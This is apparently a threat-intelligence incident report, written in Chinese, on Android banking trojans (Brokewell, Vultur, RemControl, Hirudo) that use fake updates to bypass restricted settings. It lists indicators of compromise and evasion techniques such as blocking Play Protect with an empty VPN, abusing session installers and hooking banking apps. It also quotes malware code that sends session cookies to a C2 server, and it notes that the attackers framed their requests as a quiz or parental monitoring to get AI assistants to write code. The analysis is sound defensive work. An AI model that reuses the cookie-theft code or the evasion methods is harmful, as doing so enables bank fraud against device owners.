# [事件] Brokewell与Anatsa与RemControl与Hirudo假更新绕受限设置

* **攻击类型**：高危权限诱导（假浏览器/系统/应用内更新诱饵 + 会话式安装器/空洞 VPN 屏蔽 Play Protect 绕过 Android 13+ 受限设置 + 无障碍接管与篡改重打包替换正版银行 App）
* **活跃时间与地区**：2024 年 3 月—2026 年 10 月 · 欧洲（奥地利、意大利、法国、西班牙、波兰、葡萄牙等）、中东（海合会成员国、伊朗/波斯语区）、北美（加拿大）及东南亚（印度尼西亚、马来西亚、泰国，代码目标清单亦覆盖中国、印度、墨西哥、摩洛哥）
* **涉事软件与样本**：
  * **Brokewell（2024-04，作者化名 `Baron Samedit` / `Brokewell Cyber Labs`）**：伪装希腊异形字 `'GοοgΙe Chrοme'`（`jcwAz.EpLIq.vcAZiUGZpK`，SHA-256 `d807070973bde0d85f260950dc764e46a0ba486f62da3e62f3b229ca3ea322f1`）、`ID Austria`（`zRFxj.ieubP.lWZzwlluca`，SHA-256 `00d35cf5af2431179b24002b3a4c7fb115380ebda496d78849bf3d10055d8a88`）、`KıarnaSıgn`（`com.brkwl.upstracking`，SHA-256 `5ebb9e5cfe091ee8e00aa67c50a4aff2da90ce9eb6aa2b703a6e0bb3364359ce`）、`Chrome`（`zRFxj.ieubP.lWZzwlluca`，SHA-256 `2ac038c44f1be53a1b652cafa4eba23af29831c7ebb75aaa00743b11c33665ea`）；配套开源工具 `Brokewell Android Loader` 专门绕过 Android 13+ 侧载无障碍限制（历史归档亦涵盖同生态 `BNL` 伪装变体及 `Anatsa` `PDF Reader: Update`、`Android System` 等两阶段释放样本）
  * **Vultur / Brunhilda 释放器（2024-03）**：Brunhilda 释放器篡改自正版 `McAfee Security`（包名 `com.wsandroid.suite`，SHA-256 `edef007f1ca60fdf75a7d5c5ffe09f1fc3fb560153633ec18c5ddb46cc75ea21` 等）；三层 Vultur 载荷包名含 `com.medical.balance`、`se.accessibility.app`、`se.talkback.app`、`com.exvpn.fastvpn`、`jk.powder.tendence`、`com.adajio.storm`，其无障碍服务冒用官方 Android 无障碍套件包名 `com.google.android.marvin.talkback`；C2 域名 `safetyfactor.online`、`cloudmiracle.store`、FCM `flandria171.appspot.com`、`newyan-1e09d.appspot.com`，分发域 `mcafee.960232.com` 等 11 个站点
  * **RemControl（2026-07 至 2026-09，代理标记 `UNKK`）**：伪装 Google Play 下载页分发 `TVTap` IPTV 释放器（域名 `tvtap-hd.app`、`tvtap-liveapp.com/dl.php`、`vpn.doneplay.site` 等，Meta Pixel ID `997470916598588` / `1909605966397328`）；释放器 SHA-256 如 `76392303f28a7e6f1463a5fa04a19faf40d51d7be6619943a914482b0f3c7f0b`，载荷 SHA-256 如 `af2decf5c5cbff0c0460ab09ad3cff497c765e3cf61e6c45f4e3b5c6a103312c`（共 9 个释放器与 9 个载荷哈希）；Telegram 死信箱 `telegram.me/ftestera`、`telegram.me/+Psyt04xu-cRjMTg0`，代理域 `bnbnhura.top`，面板 `definatelynoone.com`、`157.90.179.116`；覆盖 30 余家欧美中东及加拿大银行
  * **Hirudo（2026-06 至 2026-10）**：伪装正常业务释放器——购物 `Shopora`（`com.agbbh.kjdrttt`，SHA-256 `f796eb9ecf516e4f1fafcf89200d9f7d8ddd234f705e63f1bc8fc3ef583f0248`）、成人视频 `1V1 X / 1v1 vip`（`com.onev.vip`，SHA-256 `0097a0406be20544e98e981075427f40789db40fe4a53b1b4523383a945328b7`）、短剧 `KoiShort`（`com.koishort.app`，SHA-256 `2e45277acfde3fb704179476b08f428f66a03670bbdbf2e8ec79c0b0333c009b`）与 `ZoyaTV`（`com.zoyatv.app`，SHA-256 `d51f2bd7ffb49c224d8eaec2c8ca1c8ab9fce2fd5fdceea01eb54296c2f47b4d`），通过 Amazon CloudFront（`d3s06yhcwfnwcx.cloudfront.net`、`d3q4tlm7pw29zr.cloudfront.net` 等）分发；Hirudo RAT 载荷 `com.zk7qpx.mv9wlt`（SHA-256 `425cd7072b5e9386ac94e97fe272980b6ef36240df6b5d77b371ab7378004c83`）与 `com.r9nkvx.qw2mpl` v7.8.166（即本地归档实样 `b2270c29b3d0a49a716730d6ef108cffec0b1a4b159dd02e93333fb85e492b99`）；C2 含 `www.helloharmonyos.com`、`jiekou.baojingtextile.cn`、`134.122.153.136`、`43.225.157.157:8766`
  * **本地归档关联实样（SHA-256）**：
    * Hirudo RAT v7.8.166（`com.r9nkvx.qw2mpl` / `NKV Verify`）：`b2270c29b3d0a49a716730d6ef108cffec0b1a4b159dd02e93333fb85e492b99`（`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/UnknownFamily_b2270c29b3d0_b2270c29b3d0a49a716730d6ef108cffec0b1a4b159dd02e93333fb85e492b99.zip` 及 `payloads/UnknownFamily_b2270c29b3d0a49a.apk`）
    * 假系统更新短信窃密器（`com.mehrafraz.sysupdate` / 波斯语 `سرویس به‌روزرسانی سیستم`）：`81b414149ac1dc0eda2758a46d4fb8ebabc082e380a27a7dbac1339d76cd3dc4`（`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/UnknownFamily_81b414149ac1_81b414149ac1dc0eda2758a46d4fb8ebabc082e380a27a7dbac1339d76cd3dc4.zip` 及 `payloads/UnknownFamily_81b414149ac1dc0e.apk`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：高仿浏览器/安全更新与娱乐购物马甲接触引流

* **行为序列与强迫交互**：
  1. **Brokewell（假 Chrome 更新与系统更新）**：受害者在正常浏览网页时遭遇高仿 Chrome 下载页，页面高度还原正版官网排版并要求安装安全更新，诱导下载携带希腊异形字包名 `'GοοgΙe Chrοme'` 的恶意 APK；过往活动还伪装为奥地利数字认证应用 `ID Austria` 或分期支付服务 `KıarnaSıgn`。
  2. **Vultur / Brunhilda（短信+电话混合社工）**：受害者先收到一条声称其账户发生大额未授权交易、要求立即回拨电话的钓鱼短信；通话期间，诈骗分子发来第二条短信，引导从伪装域名下载被篡改植入恶意载荷的 `McAfee Security` 应用（因保留正版 McAfee 功能而在早期免杀率极高）。
  3. **RemControl（Meta 恶意广告 + 伪 Google Play IPTV 页）**：攻击者通过 Meta 广告平台（嵌入 Meta Pixel 追踪转化）投放意大利语高仿 Google Play 商店页面，利用 Play 商店未上架第三方电视应用 `TVTap` 的背景诱导侧载，且仅对移动端 User-Agent 与意大利本地 IP 放行下载。
  4. **Hirudo（真业务短剧/购物壳 + 商业归因投放）**：受害者通过商业广告与 OpenInstall 归因链路从 Amazon CloudFront 下载功能真实的购物（`Shopora`）、短剧（`ZoyaTV`/`KoiShort`）或视频（`1V1 X`）母体释放器；母体在后台默默加载商城/剧集 WebView 掩护的同时，检测目标 RAT 载荷是否已安装并获权。
* **真实诱骗原话 / 界面文案**：

> **【Brokewell 假 Chrome 更新钓鱼页原话】**
> * `"An update is required / Update Chrome / The secure update is here"`（直译：需要更新 / 更新 Chrome / 安全更新已就绪）
>
> **【Vultur 假 McAfee 无障碍恐吓弹窗原话】**
> * `"Your system not safe, service McAfee Master Protection turned off. For using full device protection turn it on."`（直译：您的系统不安全，McAfee 主防护服务已关闭。为使用完整设备保护请将其开启。）

![阶段 1 实景（报告原图）：ThreatFabric 实证对比图——左侧为正版 Google Chrome 下载页，右侧为分发 Brokewell 的高仿 Chrome 假更新页（将文案替换为“An update is required / Update Chrome / The secure update is here”）。](../../../../assets/report_screenshots/p1_perm/www-threatfabric-com-47863fcabd_504d546c.png)

![阶段 1 实景（报告原图）：ThreatFabric 情报平台收录的 Brokewell.A 伪装样本，包含 ID Austria、KıarnaSıgn 与 Chrome 等高仿应用名。](../../../../assets/report_screenshots/p1_perm/www-threatfabric-com-47863fcabd_10a946b7.png)

#### 阶段 2：两阶段释放、空洞 VPN 断网与会话式安装器绕过 Android 13+ 受限设置

* **行为序列与强迫交互**：
  1. **应用内假“更新”诱发二阶段安装（Hirudo / RemControl / Brokewell）**：母体应用（Dropper）本身仅声明极少敏感权限以降低应用商店或用户审查警惕；运行时一旦检测到核心载荷未安装，便弹出应用内假“更新”提示（如 Hirudo 的购物/短剧壳、RemControl 的 `TVTap` 更新屏、以及 `Brokewell Android Loader`）。
  2. **空洞本地 VPN 屏蔽 Google Play Protect（RemControl 与 Hirudo）**：在诱导用户同意二阶段安装前，RemControl 释放器先申请 `BIND_VPN_SERVICE` 启动本地空洞 VPN 隧道，将 Google Play 商店包名 `com.android.vending` 加入拦截列表彻底断网，阻止 Play Protect 对待装载荷进行实时云端扫描；Hirudo 的部分购物释放器同样在安装载荷期间拉起黑洞 VPN 切断设备 IPv4 流量。
  3. **Android Keystore 本机现签与 `PackageInstaller.SessionParams` 绕过受限设置**：RemControl 在受害者本机 Android Keystore 动态生成唯一签名证书（主题 `CN=Android Debug, O=Android, C=US`）为载荷重签名，使每台设备上的安装包哈希与签名唯一；随后通过基于会话的 `PackageInstaller.SessionParams` 接口安装启动二阶段载荷，借此绕过 Android 13 及以上系统针对普通侧载 APK 施加的无障碍“受限设置（Restricted Settings）”灰色锁定限制。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（RemControl / Hirudo）】**
> * RemControl 释放器在启动页 WebView 中向受害者展示「TVTap 更新界面」，依次引导点击安装、授予 `BIND_VPN_SERVICE` 权限及「允许安装其他应用」权限；Hirudo 则在真购物/短剧界面中弹出「应用内更新」提示引导安装附带的独立 RAT 安装包。

#### 阶段 3：无障碍权限劫持、伪造系统更新遮罩与假安全告警诱骗

* **行为序列与强迫交互**：
  1. **立即请求无障碍并诱导“拆盾”**：二阶段载荷（如 RemControl、Brokewell、Vultur 第一层载荷）启动后即引导用户开启无障碍服务；Vultur 更直接将恶意无障碍服务包名伪装为官方 Android 无障碍套件 `com.google.android.marvin.talkback`，并在获权后自动替自己授予“安装未知来源应用”权限以静默安装后续载荷。
  2. **Brokewell 假更新遮罩掩护后台操作**：Brokewell 通过 `showOVLAY` 指令在前台展示全屏假系统更新提示遮挡真实操作，并支持 `doEnableUnknownSourceInstall`、`askLOCKPIN`（假锁屏密码界面）与 `doPINAutoUnlockScreen` 自动解锁屏幕。
  3. **本地关联轻量假系统更新样本对比（`com.mehrafraz.sysupdate` / `81b41414`）**：同期归档的波斯语假系统更新样本 `"سرویس به‌روزرسانی سیستم"` 不使用无障碍服务，而是冷启动直接在桌面弹出联系人与短信运行时权限请求框，借“系统更新服务”名义直接收割通讯录与短信。
* **真实诱骗原话 / 界面文案**：

> **【Brokewell 假系统更新全屏遮罩原话（`showOVLAY` 指令）】**
> * `"Android is updating... Please dont turn off device."`（直译：Android 正在更新中……请勿关闭设备。）
>
> **【本地实样 `81b41414` 桌面权限请求框实拍原话】**
> * `"Allow سرویس به‌روزرسانی سیستم to access your contacts?"`（波斯语应用名直译：是否允许“系统更新服务”访问您的通讯录？）

![阶段 3 实景（本机实拍）：本地关联假系统更新样本 com.mehrafraz.sysupdate（81b414149ac1）真机实拍——波斯语伪装应用名“系统更新服务”在桌面直接触发联系人权限授权框。](../../../../assets/samples/android/81b414149ac1_emu_step1.png)

#### 阶段 4：覆盖层、Cookie 窃取与篡改版银行 App 直接替换正版（Hirudo）

* **行为序列与强迫交互**：
  1. **动态 WebView 覆盖层与 AI 辅助生成的钓鱼页（RemControl）**：RemControl 通过无障碍监测前台 App，命中 C2 下发的目标清单后从 `/overlay/{result_id}` 动态加载全屏 WebView 覆盖层窃取网银 PIN、移动银行码与卡有效期；提交后响应 `Android.close()` 关闭覆盖层恢复真银行界面（组团将后台 API 包装为“quiz（测验）”与“parental-monitoring（家长监控）”欺骗 AI 助手生成部分代码与 HTML）。
  2. **真网页会话 Cookie 截获（Brokewell）**：Brokewell 在自建 WebView 中加载真实银行登录页并重写 `onPageFinished`，待受害者完成登录后直接调用 `CookieManager` 导出全部会话 Cookie 回传 C2，此外还具备全量无障碍事件记录、通话记录/定位/录音及实时屏幕推流远程接管能力。
  3. **透明结账覆盖层与打补丁副本直接替换正版银行 App（Hirudo）**：
     * 受害者在诱饵购物/短剧壳内发起支付时，Hirudo 载荷在其订单页上方叠加支持 8 种语言（含马来西亚 Maybank 品牌）的透明 WebView 假结账页窃取支付 PIN（`appPayPwd`）并返回伪造支付成功回执；另有全屏假手势锁屏与无障碍锁屏采集以获取解锁凭据。
     * **最具破坏性的替换攻击**：针对印尼 7 家银行的 8 款特定 App，Hirudo 通过无障碍检测到正版银行应用并比对签名后，弹出假“更新”提示，同时利用无障碍自动调起系统卸载器移除正版 App（因测试密钥签名无法覆盖安装），并从 `d3q4tlm7pw29zr.cloudfront.net` 下载注入了内部 Hook 引擎的篡改版银行 APK 自动完成替换安装。

#### 阶段 5：防撤权、防卸载回环与端内安全检查致盲

* **行为序列与强迫交互**：
  1. **多语言设置/卸载页自动回弹（RemControl / Vultur / Brokewell）**：RemControl 内置超过 30 种语言的应用管理、无障碍设置与恢复出厂设置界面字符串，一旦检测到用户进入相关页面即自动触发返回键；Vultur 通过 `vnc.blocked.packages` 拦截指定安全软件并弹回或展示 `"Temporarily Unavailable"` 假提示；Brokewell 提供 `doFlipANTI_UNINSTALL` 自保护开关。
  2. **银行 App 内部致盲（Hirudo YAHFA + Dobby Hook 引擎）**：被替换安装的篡改版银行 App 保留原包名与几乎全部原版代码，仅在 `Application` 类注入单行加载代码。当检测到 Hirudo RAT 写入的触发文件后，Hook 引擎从内部接管安全校验：查询应用签名时伪造返回正版银行证书、查询已启用无障碍服务时返回空列表、剥离防截屏 `FLAG_SECURE` 以放行 WebRTC 实时看屏、使用公开泄露的 keybox 伪造密钥认证，并通过明文 HTTP（`http://43.225.157.157:8766/request_token`）将 Play Integrity 请求中继至攻击者服务器返回伪造通过裁决。

---

### 真实样本静态逆向与代码对抗特征

* **Brokewell WebView 会话 Cookie 窃取方法（ThreatFabric 逆向披露）**：
  ```java
  public final void onPageFinished(WebView webView0, String s) {
      new Thread(new Runnable() {
          @Override
          public final void run() {
              try {
                  JSONObject dataToSend = new JSONObject();
                  try {
                      dataToSend.put("routing", "/webv/dump-cookies");
                      dataToSend.put("apk_id", com.brkwl.upstracking.WebvInject.f.this.a);
                      dataToSend.put("mycks", CookieManager.getInstance().getCookie(s));
                      dataToSend.put("myurl", s);
                  } catch(JSONException jSONException0) {
                      jSONException0.printStackTrace();
                  }
                  AccSrvc.encryptAndSendData(dataToSend.toString());
              } catch(Exception exception0) {
                  exception0.printStackTrace();
              }
          }
      }).start();
  }
  ```
* **RemControl 技术对抗指纹（Group-IB 逆向披露）**：
  * 核心类 `RemControlApp` 与 `Branding`（含 `AFF="UNKK"`、地区 `TAG` 如 `IT-NEW4`/`FR-NEW4`/`pt-v3`/`ARABIC2` 以及 Telegram 死信箱标记 `numeraZZZas`，以其 SHA-256 前/后 16 字节分别作 AES-128-CBC 密钥与 IV 解密 C2 地址）。
  * 释放器通过 `BIND_VPN_SERVICE` 将 `com.android.vending` 加入 VPN 拦截包列表；使用 `PackageInstaller.SessionParams` 与 Keystore 现签证书绕过检测与 Android 13+ 限制；载荷字符串采用 Base64+XOR 混淆，新代样本额外采用签名证书派生密钥的自定义 DEX 加壳器。
  * 屏幕与输入采集结合 `AccessibilityService.takeScreenshot()`（WEBP 编码）与 JSON 树并行推流，并针对 AOSP、MIUI、华为、ColorOS、One UI、OnePlus 等 10 种 OEM 锁屏组件提取九宫格坐标。
* **Vultur 三阶段分片解密与原生抗分析（NCC Group 逆向披露）**：
  * 释放器（`com.wsandroid.suite`）通过原生方法 `Lib.d()` 使用 `AES/ECB/PKCS5Padding` 解密 `assets/78a01b34-2439-41c2-8ab7-d97f3ec158c6` 得到载荷 #1；载荷 #1 解密 `assets/data` 得到载荷 #2；载荷 #2 使用 `AES/CFB/NoPadding`（密钥 `SBhXcwoAiLTNIyLK`）解密 `a.int` 得到最终 DEX 载荷 #3，载荷 #2 与 #3 互相调用且将配置存入加密 `SharedPreferences`；全链路通过 `/ejr/` 端点使用 AES+Base64 封装的 JSON-RPC 2.0 及 41 条基于 UUID/短 ID 的 FCM 指令控制。
* **Hirudo 本地归档实样与篡改机制（`b2270c29` / `com.r9nkvx.qw2mpl` v7.8.166 与 `81b41414`）**：
  * `b2270c29` 实样体积 48.17 MB，含 4 个 DEX、772 个 ZIP 条目，呈现 `AndroidManifest.xml` 加密反分析特征（常规解压提示口令保护）；目录与组件显示 `com.nirenr.talkman.Activity.ShoporaPinActivity`、`TestUpdateDialog`、`PermissionFlowProxyActivity`、`SimpleScreenShareService`、`A11yScreenOffSilentAudioService`、`res/layout/activity_fake_accessibility.xml`，并集成端侧 OCR（`libmlkit_google_ocr_pipeline.so`）、MQTT（`libmqttx.so`）与 WebRTC（`libjingle_peerconnection_so.so`），与 ThreatFabric 披露的 Hirudo RAT 架构完全吻合。
  * 篡改版银行 App 在 `Application` 类注入单行 Hook 触发器，联动 `YAHFA`（Java 方法替换）与 `Dobby`（Native Hook）完成签名、无障碍、`FLAG_SECURE` 与 Play Integrity 四重内部致盲。
  * 对比轻量样本 `81b41414`（`com.mehrafraz.sysupdate`，16,938 字节，单 DEX 7,336 字节）：仅含 `GrantActivity` 与 4 项敏感权限（`QUERY_ALL_PACKAGES`、`READ_CONTACTS`、`READ_SMS`、`RECEIVE_SMS`），无任何无障碍服务注册，直连硬编码 C2 `http://138.124.102.163:2083/collect` 回传短信与联系人。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ThreatFabric: Brokewell Banking Malware (2024-04-25)](https://www.threatfabric.com/blogs/brokewell-do-not-go-broke-by-new-banking-malware)
  * [ThreatFabric: Hirudo From Fake Updates to Patched Banking Apps (2026-10-14)](https://www.threatfabric.com/blogs/hirudo-from-fake-updates-to-patched-banking-apps)
  * [Group-IB: RemControl Android Banking Trojan (2026-09-23)](https://www.group-ib.com/blog/remcontrol-android-banking-trojan)
  * [NCC Group: Android Malware Vultur (2024-03-28)](https://www.nccgroup.com/research/android-malware-vultur-expands-its-wingspan)
* **真实下载样本**：
  * `b2270c29b3d0a49a716730d6ef108cffec0b1a4b159dd02e93333fb85e492b99`（Hirudo RAT v7.8.166 / `com.r9nkvx.qw2mpl` / `NKV Verify`）— [MalwareBazaar 档案](https://bazaar.abuse.ch/sample/b2270c29b3d0a49a716730d6ef108cffec0b1a4b159dd02e93333fb85e492b99/) ｜ 本地路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/UnknownFamily_b2270c29b3d0_b2270c29b3d0a49a716730d6ef108cffec0b1a4b159dd02e93333fb85e492b99.zip`；`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/UnknownFamily_b2270c29b3d0a49a.apk`
  * `81b414149ac1dc0eda2758a46d4fb8ebabc082e380a27a7dbac1339d76cd3dc4`（`com.mehrafraz.sysupdate` / `سرویس به‌روزرسانی سیستم`）— [MalwareBazaar 档案](https://bazaar.abuse.ch/sample/81b414149ac1dc0eda2758a46d4fb8ebabc082e380a27a7dbac1339d76cd3dc4/) ｜ 本地路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/UnknownFamily_81b414149ac1_81b414149ac1dc0eda2758a46d4fb8ebabc082e380a27a7dbac1339d76cd3dc4.zip`；`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/UnknownFamily_81b414149ac1dc0e.apk`
* 本地真实样本总库归档（SHA-256 `d51f2bd7ffb49c224d8eaec2c8ca1c8ab9fce2fd5fdceea01eb54296c2f47b4d`）：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/Unknown_d51f2bd7ffb49c224d8eaec2c8ca1c8ab9fce2fd5fdceea01eb54296c2f47b4d.zip`；静态特征：REQUEST_INSTALL_PACKAGES, FOREGROUND_SERVICE
* 本地真实样本总库归档（SHA-256 `2e45277acfde3fb704179476b08f428f66a03670bbdbf2e8ec79c0b0333c009b`）：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/Unknown_2e45277acfde3fb704179476b08f428f66a03670bbdbf2e8ec79c0b0333c009b.zip`；静态特征：REQUEST_INSTALL_PACKAGES, FOREGROUND_SERVICE
